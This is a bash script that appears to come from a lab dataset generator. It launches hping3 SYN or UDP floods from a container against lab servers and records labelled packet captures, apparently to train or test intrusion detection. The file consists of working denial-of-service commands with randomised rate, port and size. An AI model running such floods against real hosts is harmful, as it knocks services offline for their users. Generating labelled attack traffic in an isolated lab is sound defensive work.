#!/usr/bin/env bash
# Transport-layer flood with hping3: SYN flood or UDP flood, randomized rate, size and port.
# hping3 varies the source port per packet. Source addresses are NOT spoofed, so flows stay
# attributable to the attacker's IP for labelling.
# Per run it picks: type (syn/udp), port, packet interval (100 us to 5 ms), packet count
# (5,000-50,000), UDP payload size (0-512 bytes), target server.
# Fix choices with env vars, e.g. TYPE=syn attacks/l4_flood.sh run1.
# Source: random attacker (lan_a/b/c). Captured on r1's servers-facing interface.
# Isolated lab only: lab servers as targets, fixed packet count plus `timeout`.
# Usage: attacks/l4_flood.sh <prefix> [syn|udp] -> captures/<prefix>_l4flood_<type>.pcap
set -euo pipefail
source "$(dirname "$0")/lib_capture.sh"
prefix="$1"
pick type syn syn udp; type="${2:-${TYPE:-$type}}"
pick target "${servers[@]}"
pick interval u100 u500 u1000 u5000
if [ "$interval" = u5000 ]; then rint count 5000 20000; else rint count 5000 50000; fi
init_capture
pick_attacker
param label L4_FLOOD
name="${prefix}_l4flood_${type}"

if [ "$type" = syn ]; then
  pick port 80 443 22 21; cmd="hping3 --syn -p $port -i $interval -c $count $target"
else
  pick port 53 123 5432 9999; rint size 0 512
  cmd="hping3 --udp -p $port -d $size -i $interval -c $count $target"; param payload_bytes "$size"
fi
param type "$type"; param target "$target:$port"; param interval "$interval"; param packets "$count"

echo "== L4 flood: $cmd =="
start_capture "$name"
$compose exec -T "$attacker" sh -c "timeout 300 $cmd" >/dev/null 2>&1 || true
stop_capture "$name"
echo "done: captures/$name.pcap"
